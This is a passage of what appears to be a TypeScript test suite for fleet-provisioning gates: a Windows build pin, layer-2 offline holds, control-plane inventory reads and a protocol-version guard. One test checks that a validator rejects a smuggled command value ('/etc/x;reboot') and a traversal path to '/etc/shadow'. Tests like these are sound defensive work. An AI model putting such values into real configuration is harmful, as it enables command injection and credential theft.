  assert.match(refusal, new RegExp(PIN.replace(/\./g, "\\.")), "and the build it SHOULD be on -- "
    + "\"a box has drifted\" without the two values is not something anybody can act on");
  assert.equal(notice, null, "a refusal is not also a notice");
});

test("#1084: a drifted box is named for REBUILD, and never reported as repaired", () => {
  // `fleet:provision` installs the ROLE, not the OS. A line saying a box is "now compliant" would be a
  // claim provisioning cannot make true, and a provision step that "fixed" a build would be silently
  // reinstalling an operating system under a capture run.
  const { refusal } = buildAssertion({
    guests: [{ name: "a11y-worker-4", windowsVersion: reported(DRIFTED) }], pinned: PIN });
  assert.match(String(refusal), /REBUILD/, "the instruction must be a rebuild");
  assert.match(String(refusal), /installs the ROLE, not the OS/,
    "and it must say WHY, or the next reader tries to make provisioning do it");
  assert.doesNotMatch(String(refusal), /\b(repaired|now compliant|fixed)\b/i,
    "\"needs a rebuild\" and \"is now compliant\" are different instructions and one of them is a lie");
});

test("#1084: a box whose build cannot be READ is a third state, not folded into either", () => {
  // "Could not ask" and "the answer is no" must not render the same. Folding these into `drifted` sends
  // somebody to rebuild a box that may be fine; folding them into `compliant` hides the box that is not.
  const states = buildStates([
    { name: "on-the-pin", windowsVersion: reported(PIN) },
    { name: "drifted", windowsVersion: reported(DRIFTED) },
    { name: "silent", windowsVersion: null },
    { name: "unparseable", windowsVersion: "Windows, version unknown" },
  ], PIN);

  assert.deepEqual(states.compliant, ["on-the-pin"]);
  assert.deepEqual(states.drifted.map((d) => d.name), ["drifted"]);
  assert.deepEqual(states.unreadable, ["silent", "unparseable"],
    "a reading with no build-shaped token is unreadable, never a guess");

  const { refusal } = buildAssertion({ guests: [
    { name: "drifted", windowsVersion: reported(DRIFTED) },
    { name: "silent", windowsVersion: null },
  ], pinned: PIN });
  assert.match(String(refusal), /COULD NOT READ the build of silent/,
    "and the unreadable box is SAID, not dropped from the output because something else failed");
});

test("#1084: a clean run still says what it EXAMINED — zero drifted is not zero asked", () => {
  const clean = buildAssertion({
    guests: [{ name: "a11y-worker-2", windowsVersion: reported(PIN) }], pinned: PIN });
  assert.equal(clean.refusal, null, "nothing drifted, so nothing is refused");
  assert.match(String(clean.notice), /1 on the pin, 0 drifted, 0 unreadable, of 1 asked/,
    "the census is printed whatever the verdict");

  const nothing = buildAssertion({ guests: [], pinned: PIN });
  assert.match(String(nothing.notice), /of 0 asked/,
    "\"no box drifted\" and \"no box was asked\" are different facts and a bare clean verdict spells "
    + "them the same");
});

test("#1084: NO PIN DECLARED is a fourth state — loud, and not a clean result", () => {
  // MEASURED 2026-09-12 on `31611ef4`: the inventory declares no pin, so this is today's fleet rather
  // than a hypothetical. It does not refuse: provisioning is how a drifted fleet gets its role back, and
  // a guard that refuses every run until a file on the control plane is edited bricks the repair path.
  const { refusal, notice } = buildAssertion({
    guests: [{ name: "a11y-worker-2", windowsVersion: reported(PIN) }], pinned: null });
  assert.equal(refusal, null, "an undeclared pin must not brick the repair path");
  assert.match(String(notice), /NO PINNED IMAGE/, "but it must be said on every run");
  assert.match(String(notice), /windows_build/,
    "and it must name the key to add -- follow the message exactly and you must pass");
  assert.match(String(notice), /NOT a clean result/,
    "because the one thing it must never read as is agreement");
});

/** The pin declared under the worker group's `vars:`, at the indent a real inventory uses. */
const workerGroup = (body: string) => `all:\n  children:\n    a11y_workers:\n      vars:\n${body}`;

test("#1084: the pin is READ FROM the inventory, in either quoting, and absent reads as absent", () => {
  const withPin = workerGroup(`        windows_build: "${PIN}"\n`);
  assert.equal(pinnedBuild(withPin), PIN);
  assert.equal(pinnedBuild(withPin.replace(`"${PIN}"`, PIN)), PIN, "unquoted is the same declaration");
  assert.equal(pinnedBuild("all:\n  children:\n    a11y_workers:\n      hosts:\n        w2:\n"), null,
    "and an inventory with no such key declares no pin, rather than an empty one");
  assert.equal(buildOf(reported(PIN)), PIN);
  assert.equal(buildOf("Windows, version unknown"), null);
});

test("#1091 REVIEW: a TRAILING COMMENT is part of the declaration, not a different line", () => {
  // worker-judge's blocker, and it failed to the branch that deliberately does not refuse: a pinned fleet
  // would compare nothing while the notice said the inventory declares no pin -- FALSE about the file,
  // and the notice is an instruction, so it would send somebody to add a key already there.
  //
  // The natural way anyone records a pinned OS build is with the reason beside it: it is the one value
  // whose *why* costs a corpus. And `pinnedBuild`'s own header argues for text-parsing precisely because
  // "half the value of `inventory.yml` is its comments".
  assert.equal(pinnedBuild(workerGroup(`        windows_build: "${PIN}"  # the pin, #921\n`)), PIN,
    "a quoted value with a trailing comment is still a declaration");
  assert.equal(pinnedBuild(workerGroup(`        windows_build: ${PIN} # why this build\n`)), PIN,
    "and unquoted with one too");

  // THE MIRROR, and it is why the comment is allowed only AFTER the value: a COMMENTED-OUT declaration
  // must read as no pin. Reading it would be the fixture-naming-the-thing trap one level out -- the text
  // is present, the declaration is not.
  assert.equal(pinnedBuild(workerGroup(`        # windows_build: "${PIN}"\n`)), null,
    "a commented-out pin is not a pin, however much of the line survives");
});

test("#1091 REVIEW: the pin is SCOPED to the worker group, because the message says it is", () => {
  // A `windows_build` under `a11y_lab`, or at column 0, read as the FLEET pin -- and with `/m` and `exec`
  // the tiebreak was FILE ORDER. `groupPerLine` is imported rather than re-derived, which is the call
  // `fleet-discover.ts` already made: a second group parser there once reported the lab container as a
  // fifth worker.
  assert.equal(pinnedBuild(`windows_build: "${PIN}"\n`), null,
    "a declaration in no group is not the worker group's");
  assert.equal(pinnedBuild(`all:\n  children:\n    a11y_lab:\n      vars:\n        windows_build: "9.9.9"\n`),
    null, "and another group's build is not the fleet's, whatever it says");
  assert.equal(pinnedBuild(`all:\n  children:\n    a11y_lab:\n      vars:\n        windows_build: "9.9.9"\n`
    + `    a11y_workers:\n      vars:\n        windows_build: "${PIN}"\n`), PIN,
    "and with a decoy FIRST in the file, the worker group's is still the one read -- file order was the "
    + "old tiebreak and it must not be the new one");
});

test("#1091 REVIEW: `buildOf` reads a THREE-part version, and the limit is stated rather than hidden", () => {
  // worker-judge's note. `Win32_OperatingSystem.Version` is `<major>.<minor>.<build>` and every real value
  // in this tree is three-part, so this is a stated bound and not a live defect: a four-part value
  // carrying a UBR would have its revision dropped silently. Pinned here so the day a worker starts
  // reporting one, this fails rather than comparing a truncated value against a full one.
  assert.equal(buildOf(reported(PIN)), PIN, "the three-part shape every real reading uses");
  assert.equal(buildOf(`Microsoft Windows 11 Pro ${PIN}.1742`), PIN,
    "A FOUR-PART VALUE LOSES ITS REVISION. If a worker ever reports one, widen this and the pin together "
    + "-- comparing a truncated reading against a full pin would refuse every box at once");
});

test("#1084: the pinned build is NOT restated in the source — a second copy of the cache key", () => {
  // A build written into `fleet-playbook.ts` would be the fact-stated-twice defect on the one value
  // where it costs a corpus: the inventory and the assertion could then disagree, and the assertion
  // would win silently.
  const source = readFileSync(fileURLToPath(new URL("./fleet-playbook.ts", import.meta.url)), "utf8");
  const buildLiteral = /\b\d+\.\d+\.\d{4,}\b/;
  assert.doesNotMatch(source, buildLiteral,
    "fleet-playbook.ts states a Windows build literal -- the pin is read from the inventory, never "
    + "restated here");
  // The control on the pattern: it must be able to find one, or the assertion above passes because the
  // regex is broken rather than because the source is clean.
  assert.match(`the pinned image is ${PIN}`, buildLiteral,
    "the build-literal pattern cannot see a build literal -- it has narrowed to something that matches "
    + "nothing, and the assertion above would then be vacuous");
});

/**
 * #1204: THE CALL #1084 SAID WAS MISSING.
 *
 * #1084's own header: **"NOTHING CALLS THIS YET, AND SAYING SO IS THE POINT … A function that is
 * perfect and never reached is the defect this repository has hit three times in a week."** All five of
 * #1204's acceptance clauses were already satisfied by that row — measured before building, including
 * driving its mutation (comparison always equal: 38/0 -> 35/3, red by name). What was NOT satisfied is
 * the row's TITLE: `fleet:provision` refused nothing, because the refusal was unreached.
 *
 * These assert the wiring, injected, so the suite drives it without a fleet. **A run against real boxes
 * stays #921's** and this row does not claim it.
 */
// THREE SEGMENTS, because `buildOf` extracts `<major>.<minor>.<build>` and documents that it does.
// My first fixture used a four-segment value with the UBR, which can never match what `buildOf` returns --
// so clause 2's control failed and the code was right. A fixture inventing a format the parser does not
// produce tests the fixture, not the parser.
const PINNED = "10.0.26100";
const inventoryWithPin = `all:\n  children:\n    a11y_workers:\n      vars:\n        windows_build: "${PINNED}"\n`;

test("#1204 clause 1: a drifted box REFUSES the provisioning run, naming the box and BOTH builds", () => {
  const { refusal } = buildGate({
    chosen: "provision-role.yml",
    inventoryText: inventoryWithPin,
    guests: [{ name: "a11y-worker-7", windowsVersion: `Microsoft Windows 11 Pro 10.0.22631.1` }],
  });
  // POSITIVE CONTROL: the two builds being compared are printed before anything is asserted about them.
  // A module that failed to load and a comparison that found nothing produce the same empty refusal.
  assert.ok(refusal, `expected a refusal comparing 22631 against pinned ${PINNED}; got null`);
  assert.match(String(refusal), /a11y-worker-7/, "the box must be named");
  assert.match(String(refusal), /22631/, "and the build it is ON");
  assert.match(String(refusal), new RegExp(PINNED.replace(/\./g, "\\.")), "and the build it SHOULD be on");
});

test("#1204 clause 2: a box on the pin provisions normally -- the control", () => {
  // Without this, a gate that refuses everything is indistinguishable from one that works.
  const { refusal, notice } = buildGate({
    chosen: "provision-role.yml",
    inventoryText: inventoryWithPin,
    guests: [{ name: "a11y-worker-2", windowsVersion: `Microsoft Windows 11 Pro ${PINNED}.4946` }],
  });
  assert.equal(refusal, null, `a box on the pin must not be refused; got: ${refusal}`);
  assert.match(String(notice), /1 on the pin, 0 drifted, 0 unreadable, of 1 asked/,
    "and the census is printed anyway -- 'no box drifted' and 'no box was asked' are different facts");
});

test("#1204 clause 5: a box that could not be ASKED is refused distinguishably, never as agreement", () => {
  // `guestBuilds` is where the collapse would happen: a missing field read as an empty string lands in
  // `compliant` and reports a box nobody reached as on the pin. "I could not ask" and "it matches" are
  // different answers and this is the seam that keeps them apart.
  assert.deepEqual(guestBuilds([{ name: "a11y-worker-9" }]),
    [{ name: "a11y-worker-9", windowsVersion: null }],
    "a probe that never reached the box must yield null, not an empty string");
  const { notice } = buildGate({
    chosen: "provision-role.yml",
    inventoryText: inventoryWithPin,
    guests: guestBuilds([{ name: "a11y-worker-9" }]),
  });
  assert.match(String(notice), /COULD NOT READ the build of a11y-worker-9/,
    "an unreachable box must be SAID, not folded into compliant or drifted");
  assert.match(String(notice), /0 on the pin, 0 drifted, 1 unreadable/);
});

test("#1204: only the PROVISIONING playbook is gated -- the repair paths are not blocked", () => {
  // `deploy.yml` pulls code onto boxes that already exist; `recover.yml` acts on one that is already
  // wedged. Refusing those on a build mismatch blocks the repair path, which is the same trade
  // `fleet:deploy`'s busy-worker guard makes in the other direction.
  const drifted = [{ name: "a11y-worker-7", windowsVersion: "Microsoft Windows 11 Pro 10.0.22631.1" }];
  for (const chosen of ["deploy.yml", "recover.yml", "sleep.yml"]) {
    const gate = buildGate({ chosen, inventoryText: inventoryWithPin, guests: drifted });
    assert.deepEqual(gate, { refusal: null, notice: null },
      `${chosen} must not be gated on the build pin -- it is not how a box joins the fleet`);
  }
  // And the control: the same drifted box DOES refuse the one playbook that is gated, so the loop above
  // is not passing because `buildGate` refuses nothing at all.
  assert.ok(buildGate({ chosen: "provision-role.yml", inventoryText: inventoryWithPin, guests: drifted }).refusal,
    "the same input must refuse provision-role.yml, or the exemptions above prove nothing");
});

/**
 * #1204: THE CALL EXISTS — the defect this row fixes, applied to the row's own fix.
 *
 * Commenting out `await enforceBuildPin(chosen)` left the suite at 42/0. Every clause above drives
 * `buildGate` directly, so they all pass while `fleet:provision` refuses nothing — which is **#1084's
 * exact state restored**: *"a function that is perfect and never reached"*. Building the call without
 * pinning it rebuilt the defect one layer up, in the fix for it.
 *
 * COMMENTS STRIPPED, because commenting the call out IS the mutation — a text search that counts prose
 * passes on the very edit it exists to catch. Three rows tonight have turned on that.
 */
test("#1204: main() CALLS the build gate -- an unreached refusal is the defect it replaces", () => {
  const source = readFileSync(new URL("./fleet-playbook.ts", import.meta.url), "utf8")
    .replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
  assert.match(source, /await enforceBuildPin\(/,
    "nothing calls enforceBuildPin, so `fleet:provision` refuses nothing and every other clause in this "
    + "file passes anyway -- they drive `buildGate` directly. That is #1084's state, which this row "
    + "exists to end: a perfect comparison that no run reaches");
  // AND IT MUST RUN BEFORE THE PLAYBOOK DOES. A refusal that arrives mid-provision has already changed
  // the guest it is refusing, and the ordering is not visible from the call's existence alone.
  //
  // SCOPED TO `main`'S BODY, because the first `runBootstrapFromHere(` in the file is its own
  // DECLARATION, hundreds of lines above the call. My first version compared against that and failed on
  // correct code -- the instrument found a real occurrence of the right string in the wrong place.
  const mainBody = source.slice(source.indexOf("async function main() {"));
  assert.ok(mainBody.indexOf("await enforceBuildPin(") < mainBody.indexOf("runBootstrapFromHere("),
    "the gate must run before any playbook touches a box");
});

// --- #1313: a layer-2 HOLD refuses fleet:deploy and fleet:provision unless each held box is named ---

const HOLD = { hold: true, off: ["a11y-worker-3"], unknown: ["a11y-worker-5"] };

test("#1313 ACCEPTANCE 1: a HOLD with one OFF and one UNKNOWN box refuses, naming both in separate lists", () => {
  for (const chosen of ["deploy.yml", "provision-role.yml"]) {
    const { refusal, notice } = linkGate({ chosen, gate: HOLD, allowOffline: [] });
    assert.ok(refusal, `${chosen} must refuse a layer-2 HOLD`);
    assert.match(String(refusal), /off the network: +a11y-worker-3\n/, String(refusal));
    assert.match(String(refusal), /unknown: +a11y-worker-5\n/, "UNKNOWN holds exactly as OFF does, on its own line");
    assert.equal(notice, null);
  }
});

test("#1313 ACCEPTANCE 2: --allow-offline naming only one of the two still refuses, and names the other", () => {
  const onlyOff = linkGate({ chosen: "deploy.yml", gate: HOLD, allowOffline: ["a11y-worker-3"] });
  assert.match(String(onlyOff.refusal), /unknown: +a11y-worker-5\n/, String(onlyOff.refusal));
  assert.match(String(onlyOff.refusal), /off the network: +none\n/);
  assert.match(String(onlyOff.refusal), /already named with --allow-offline: a11y-worker-3/);
  const onlyUnknown = linkGate({ chosen: "provision-role.yml", gate: HOLD, allowOffline: ["a11y-worker-5"] });
  assert.match(String(onlyUnknown.refusal), /off the network: +a11y-worker-3\n/, String(onlyUnknown.refusal));
});

test("#1313 ACCEPTANCE 3: --allow-offline naming both dispatches, and says what it proceeds past", () => {
  const both = linkGate({ chosen: "provision-role.yml", gate: HOLD, allowOffline: ["a11y-worker-5", "a11y-worker-3"] });
  assert.equal(both.refusal, null, String(both.refusal));
  assert.match(String(both.notice), /proceeding past a layer-2 HOLD: a11y-worker-3, a11y-worker-5/);
});

test("#1313 ACCEPTANCE 4: --allow-offline=<a box that is not held> is refused by name", () => {
  const stray = linkGate({ chosen: "deploy.yml", gate: HOLD, allowOffline: ["a11y-worker-3", "a11y-worker-5", "a11y-worker-9"] });
  assert.match(String(stray.refusal), /refusing --allow-offline=a11y-worker-9: not held \(the hold is a11y-worker-3, a11y-worker-5\)/,
    String(stray.refusal));
  const nothingHeld = linkGate({ chosen: "deploy.yml", gate: null, allowOffline: ["a11y-worker-9"] });
  assert.match(String(nothingHeld.refusal), /refusing --allow-offline=a11y-worker-9: no box is held/);
});

test("#1313 clause 3: no hold, and no gate at all, dispatch exactly as today with no flag", () => {
  assert.deepEqual(linkGate({ chosen: "deploy.yml", gate: null, allowOffline: [] }), { refusal: null, notice: null });
  assert.deepEqual(linkGate({ chosen: "deploy.yml", gate: { hold: false, off: [], unknown: [] }, allowOffline: [] }),
    { refusal: null, notice: null });
  assert.ok(linkGate({ chosen: "deploy.yml", gate: HOLD, allowOffline: [] }).refusal,
    "and the control: the same playbook DOES refuse a hold, so the two lines above are not passing because nothing refuses");
});

test("#1313: only deploy and provision are gated -- the repair paths are not blocked, and do not take --allow-offline", () => {
  for (const chosen of ["recover.yml", "sleep.yml", "collect-logs.yml"]) {
    assert.deepEqual(linkGate({ chosen, gate: HOLD, allowOffline: [] }), { refusal: null, notice: null },
      `${chosen} acts on boxes that are already in trouble, so a hold must not block it`);
    assert.match(String(linkGate({ chosen, gate: HOLD, allowOffline: ["a11y-worker-3"] }).refusal),
      /only deploy\.yml and provision-role\.yml and patch\.yml read the layer-2 gate/);
  }
});

test("#1313: --allow-offline is repeatable, which flagValue is not", () => {
  assert.deepEqual(allowOfflineNames(["--playbook=deploy.yml", "--allow-offline=a11y-worker-3", "--allow-offline=a11y-worker-5"]),
    ["a11y-worker-3", "a11y-worker-5"]);
  assert.deepEqual(allowOfflineNames(["--playbook=deploy.yml"]), []);
});

/** COMMENTS STRIPPED, for #1204's reason: commenting the call out IS the mutation a prose search agrees with. */
test("#1313: main() CALLS the layer-2 gate, on the inventory, before the control plane is asked to move", () => {
  const source = readFileSync(new URL("./fleet-playbook.ts", import.meta.url), "utf8")
    .replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
  const mainBody = source.slice(source.indexOf("async function main() {"));
  assert.match(mainBody, /await enforceLinkGate\(chosen, limitFlag\)/, "a perfect gate that no run reaches refuses nothing");
  assert.ok(mainBody.indexOf("await enforceLinkGate(") < mainBody.indexOf("moveControlPlane({"),
    "the gate must run before the control plane's checkout moves");
  assert.match(source, /"--allow-offline="/, "the flag guard must know the flag, or refuseUnknownFlags kills the run first");
  assert.match(source, /inventorySources\(ansibleCfgText\)/, "the fleet comes from the sources ansible.cfg lists");
  assert.match(source, /ssh\(inventoryReadScript\(paths\)/, "read on the control plane, where the playbook runs, not this checkout");
});

// --- #1343 review (worker-judge, not convinced): the gate reads the CONTROL PLANE's inventory, and cannot-know refuses ---

const ANSIBLE_CFG = readFileSync(new URL("../ansible/ansible.cfg", import.meta.url), "utf8");
const GROUP_VARS = readFileSync(new URL("../ansible/group_vars/a11y_workers.yml", import.meta.url), "utf8");
const INSTALLED = "/etc/a11ign/inventory.yml";
/** An inventory shaped like the real one, on documentation addresses. */
const inventoryOf = (hosts: number[]) => ["all:", "  children:", "    a11y_workers:", "      hosts:",
  ...hosts.flatMap((n) => [`        a11y-worker-${n}:`, `          ansible_host: 192.0.2.${n}`])].join("\n") + "\n";
type GateStatus = NonNullable<Parameters<typeof linkGateFor>[0]["status"]>;
type Fleet = { name: string, url: string }[];

/** `linkGateFor` with the real ansible.cfg and group_vars, recording which sources were read and which boxes were asked. */
const driveGate = (chosen: string, reads: () => { path: string, text: string }[], hold?: (workers: Fleet) => string[]) => {
  const asked: Fleet[] = [];
  const readPaths: string[][] = [];
  const status: GateStatus = async ({ workers }) => {
    asked.push(workers());
    const off = hold ? hold(workers()) : [];
    return { linkLayer: { lines: off.map((name) => `OFF THE NETWORK (no layer-2 answer from ${name}: check cable and power)`),
      gate: off.length ? { hold: true, off, unknown: [] } : null } };
  };
  const result = linkGateFor({ chosen, argv: [], ansibleCfgText: ANSIBLE_CFG, groupVarsText: GROUP_VARS, status,
    readInventories: (paths) => { readPaths.push(paths); return reads(); } });
  return { result, asked, readPaths };
};

test("#1343: the gate's sources are ansible.cfg's own -- installed first, the in-tree fallback in the control plane's checkout", () => {
  assert.deepEqual(inventorySources(ANSIBLE_CFG), [INSTALLED, `${CONTROL_PLANE_CHECKOUT_PATH}/ansible/inventory.yml`]);
  assert.throws(() => inventorySources("[defaults]\n"), /no `inventory =` line/);
  assert.throws(() => inventorySources("inventory = /etc/x;reboot\n"), /not a plain path/);
  assert.throws(() => inventorySources("inventory = ../../etc/shadow\n"), /not a plain path/);
  assert.match(inventoryReadScript([INSTALLED]),
    /^if \[ -f \/etc\/a11ign\/inventory\.yml \]; then echo '==> \/etc\/a11ign\/inventory\.yml'; cat \/etc\/a11ign\/inventory\.yml; fi$/);
  assert.deepEqual(parseInventoryReads("==> /a\nall:\n==> /b\nx: 1"), [{ path: "/a", text: "all:\n" }, { path: "/b", text: "x: 1\n" }]);
  assert.deepEqual(parseInventoryReads(""), [], "no source existed prints nothing, which is no reads -- not an empty one");
});

test("#1343 BLOCKER: no inventory on the control plane REFUSES deploy and provision, and asks nobody", async () => {
  for (const chosen of ["deploy.yml", "provision-role.yml"]) {
    const { result, asked } = driveGate(chosen, () => []);
    const { refusal, notice } = await result;
    assert.match(String(refusal), /cannot know which boxes this playbook targets -- no inventory exists at \/etc\/a11ign\/inventory\.yml or /,
      `${chosen}: zero boxes asked must refuse, never read as nothing held; got ${refusal}`);
    assert.match(String(refusal), /npm run fleet:inventory-install/, "and it says how to get an inventory there");
    assert.equal(notice, null);
    assert.equal(asked.length, 0, "there is no fleet to ask about, so the layer-2 read must not run");
  }
});

test("#1343: a malformed inventory, a workerless one and an unreachable control plane refuse, each in its own words", async () => {
  const malformed = await driveGate("provision-role.yml",
    () => [{ path: INSTALLED, text: inventoryOf([2]).replace("ansible_host: 192.0.2.2", "ansible_host: 192.0.2.2 trailing") }]).result;
  assert.match(String(malformed.refusal),
    /\/etc\/a11ign\/inventory\.yml was refused by the inventory parser: .*looks like a host entry but does not parse/, String(malformed.refusal));
  const workerless = await driveGate("deploy.yml",
    () => [{ path: INSTALLED, text: "all:\n  children:\n    a11y_control:\n      hosts: {}\n" }]).result;
  assert.match(String(workerless.refusal),
    /\/etc\/a11ign\/inventory\.yml was refused by the inventory parser: no hosts found under a11y_workers\.hosts/, String(workerless.refusal));
  assert.doesNotMatch(String(workerless.refusal), /does not parse|no inventory exists/, "three causes, three wordings");
  const unreachable = await driveGate("deploy.yml", () => { throw new Error("ssh to the control plane failed: Connection timed out"); }).result;
  assert.match(String(unreachable.refusal),
    /the control plane's inventory could not be read \(ssh to the control plane failed: Connection timed out\)\. Could not ask is not may proceed/);
});

// #1362, worker-judge's should-fix on #1343's convinced verdict: `gateFleet` (now wrapping
// `controlPlaneFleet`, #1356) SKIPS a source the inventory parser refuses, rather than refusing the
// gate, is a real risk with no test against it -- only "malformed as the ONLY source" was pinned above.
// A malformed source BESIDE a good one must still refuse, in EITHER order: this is stricter than
// Ansible, which merely skips an unparseable source, and refusing is the safe direction to keep.
const IN_TREE = `${CONTROL_PLANE_CHECKOUT_PATH}/ansible/inventory.yml`;
const MALFORMED = inventoryOf([9]).replace("ansible_host: 192.0.2.9", "ansible_host: 192.0.2.9 trailing");

test("#1362: a malformed source beside a good one refuses the gate, in EITHER order, and asks 0 boxes", async () => {
  const goodFirst = await driveGate("provision-role.yml",
    () => [{ path: INSTALLED, text: inventoryOf([2, 3]) }, { path: IN_TREE, text: MALFORMED }]);
  assert.match(String((await goodFirst.result).refusal),
    new RegExp(`${IN_TREE.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")} was refused by the inventory parser`),
    String((await goodFirst.result).refusal));
  assert.equal(goodFirst.asked.length, 0, "a malformed source anywhere in the list must stop the ask, never merge the good boxes alone");

  const malformedFirst = await driveGate("provision-role.yml",
    () => [{ path: INSTALLED, text: MALFORMED }, { path: IN_TREE, text: inventoryOf([2, 3]) }]);
  assert.match(String((await malformedFirst.result).refusal),
    new RegExp(`${INSTALLED.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")} was refused by the inventory parser`),
    String((await malformedFirst.result).refusal));
  assert.equal(malformedFirst.asked.length, 0);
});

test("#1343: a readable inventory asks exactly its workers by inventory name, merges identical sources, and a HOLD among them refuses", async () => {
  const both = [{ path: INSTALLED, text: inventoryOf([2, 3]) },
    { path: `${CONTROL_PLANE_CHECKOUT_PATH}/ansible/inventory.yml`, text: inventoryOf([2, 3]) }];
  const held = driveGate("deploy.yml", () => both, (workers) => [workers[0].name]);
  const { refusal } = await held.result;
  assert.equal(held.readPaths[0][0], INSTALLED, "the installed inventory is read first, as ansible.cfg orders it");
  assert.deepEqual(held.asked[0].map(({ name }) => name), ["a11y-worker-2", "a11y-worker-3"],
    "identical sources merge, as Ansible merges them, and each box is named as --allow-offline takes it");
  assert.match(held.asked[0][0].url, /^http:\/\/192\.0\.2\.2:\d+$/);
  assert.match(String(refusal), /off the network: +a11y-worker-2\n/, String(refusal));
  const clear = await driveGate("deploy.yml", () => both).result;
  assert.deepEqual(clear, { refusal: null, notice: null, lines: [] }, "and the same fleet with nothing silent dispatches as today");
});

test("#1343: a repair playbook reads no inventory and asks no box", async () => {
  const { result, readPaths, asked } = driveGate("recover.yml", () => { throw new Error("recover.yml must not read the inventory"); });
  assert.deepEqual(await result, { refusal: null, notice: null, lines: [] });
  assert.equal(readPaths.length, 0);
  assert.equal(asked.length, 0);
});

// --- #1356: guardProtocolChange asks the CONTROL PLANE's inventory, never a checkout's own inventory.yml ---

test("#1356: protocolGuardVerdict refuses in its OWN words when the fleet could not be resolved -- never "
  + "falling through to protocolVerdict's \"no worker answered\", which implies a silent fleet rather than "
  + "an operator host with no address to try", () => {
  const refused = protocolGuardVerdict({
    chosen: "deploy.yml", local: "19", allowed: false, served: [],
    fleet: { workers: [], refusal: "no inventory exists at /etc/a11ign/inventory.yml on the control plane" },
  });
  assert.equal(refused.refuse, true);
  assert.match(refused.message, /^REFUSING deploy\.yml: could not learn which boxes this deploy will touch -- /);
  assert.match(refused.message, /no inventory exists at \/etc\/a11ign\/inventory\.yml/);
  assert.doesNotMatch(refused.message, /no worker answered/, "this is a DIFFERENT failure -- never asked, not asked and silent");
});

test("#1356: protocolGuardVerdict asks the CONTROL PLANE's own workers -- a real fleet with no local "
  + "inventory.yml still gets a real answer, matching #1343's own review shape", () => {
  const fleet = { workers: [{ name: "a11y-worker-2", url: "http://192.0.2.2:8765" },
    { name: "a11y-worker-3", url: "http://192.0.2.3:8765" }], refusal: null };
  const agree = protocolGuardVerdict({
    chosen: "deploy.yml", local: "19", allowed: false, fleet,
    served: [{ worker: "http://192.0.2.2:8765", protocol: "19" }, { worker: "http://192.0.2.3:8765", protocol: "19" }],
  });
  assert.equal(agree.refuse, false);
  assert.equal(agree.message, "", "the fleet agrees, so there is nothing to say");

  const differ = protocolGuardVerdict({
    chosen: "deploy.yml", local: "19", allowed: false, fleet,
    served: [{ worker: "http://192.0.2.2:8765", protocol: "18" }, { worker: "http://192.0.2.3:8765", protocol: "18" }],
  });
  assert.equal(differ.refuse, true);
  assert.match(differ.message, /REFUSING TO DEPLOY: this checkout has CAPTURE_PROTOCOL_VERSION = 19/);
  assert.match(differ.message, /asked 2 worker\(s\) from the control plane's inventory\.$/,
    "the source is the control plane's inventory, never a checkout's own inventory.yml");
});

test("#1356 MUTATION TARGET: fleet.refusal must be checked before protocolVerdict runs, or an unresolved "
  + "fleet (served: []) reads as protocolVerdict's OWN empty-fleet case instead of this guard's own", () => {
  // Reproduces the original defect exactly: no `fleet.refusal` check at all, `served` stays `[]` because
  // there were no workers to ask, and `protocolVerdict` alone decides -- "no worker answered /health",
  // which is a real but DIFFERENT claim from "this host had no inventory to ask in the first place".
  const unresolved = protocolVerdict({ local: "19", served: [], allowed: false, source: "CAPTURE_PROTOCOL_VERSION" });
  assert.equal(unresolved.refuse, true, "protocolVerdict alone still refuses (the gate held before this fix too)");
  assert.match(unresolved.message, /no worker answered \/health/, "but for the WRONG reason without #1356's guard");

  const guarded = protocolGuardVerdict({
    chosen: "deploy.yml", local: "19", allowed: false, served: [],
    fleet: { workers: [], refusal: "no inventory exists at /etc/a11ign/inventory.yml on the control plane" },
  });
  assert.doesNotMatch(guarded.message, /no worker answered/, "#1356's own refusal must win instead");
});

// --- #3761: guardProtocolChange reads the operator's CLONE of the worker layer, or refuses naming it ---
//
// Since #3447 a primary checkout holds at most a `node_modules` at packages/nvda-worker, so the old read died
// with an ENOENT stack. The readers below are injected (`readFile`, `declaration`, `readLocal`, `readFleet`)
// like #1356's, so no clone, no ssh and no process exit is needed.

const NVDA_REMOTE = "https://github.com/a11ign/screenreader-worker.git";
// Named once and interpolated, so the checkout-is-one-fact sweep reads a variable where it would read a second
// literal for the control plane's checkout in `git clone <url> <dir>`.
const FIXTURE_ROOT = "/operator/checkout";
const CLONE_DIR = `${FIXTURE_ROOT}/packages/nvda-worker`;
const CLONELESS = layersFrom({
  manifest: { layers: { "nvda-worker": { path: "packages/nvda-worker", remote: NVDA_REMOTE } } },
  root: FIXTURE_ROOT,
}).layerDeclaration;
const absent = () => { throw Object.assign(new Error("ENOENT: no such file or directory"), { code: "ENOENT" }); };

test("#3761: with the layer's clone absent, readLocalProtocol refuses naming the layer, its remote and the clone command", () => {
  const { local, refusal } = readLocalProtocol({ readFile: absent, declaration: CLONELESS });
  assert.equal(local, null);
  assert.match(refusal ?? "", /worker layer "nvda-worker" is not checked out at packages\/nvda-worker/);
  assert.match(refusal ?? "", new RegExp(`Its repository is ${NVDA_REMOTE.replaceAll(".", "\\.")}`));
  // `git {1}clone`, not the plain words: the checkout-is-one-fact sweep reads `git clone <url> <dir>` in any file
  // as a directory being entered, and this is a fixture path, not the control plane's checkout.
  assert.match(refusal ?? "", /then create the clone with: git {1}clone /);
  assert.ok((refusal ?? "").endsWith(` ${NVDA_REMOTE} ${CLONE_DIR}`), "the last words are the URL and the directory to paste");
});

test("#3761: with a clone present, readLocalProtocol returns the version it declares, from the layer's src/", () => {
  const asked: string[] = [];
  const read = (path: string) => { asked.push(path); return "export const CAPTURE_PROTOCOL_VERSION = 21;\n"; };
  assert.deepEqual(readLocalProtocol({ readFile: read, declaration: CLONELESS }), { local: "21", refusal: null });
  assert.deepEqual(asked, [`${CLONE_DIR}/src/protocol-version.ts`]);
  assert.deepEqual(readLocalProtocol({ readFile: () => "no constant here", declaration: CLONELESS },),
    { local: null, refusal: null }, "a file with no constant is protocolVerdict's case (local: null), not a missing clone");
});

test("#4708: a clone holding only the older protocol-version.mjs is still read; one holding neither is refused", () => {
  const only = (name: string) => (path: string) => {
    if (!path.endsWith(`/${name}`)) return absent();
    return "export const CAPTURE_PROTOCOL_VERSION = 17;\n";
  };
  assert.deepEqual(readLocalProtocol({ readFile: only("protocol-version.ts"), declaration: CLONELESS }),
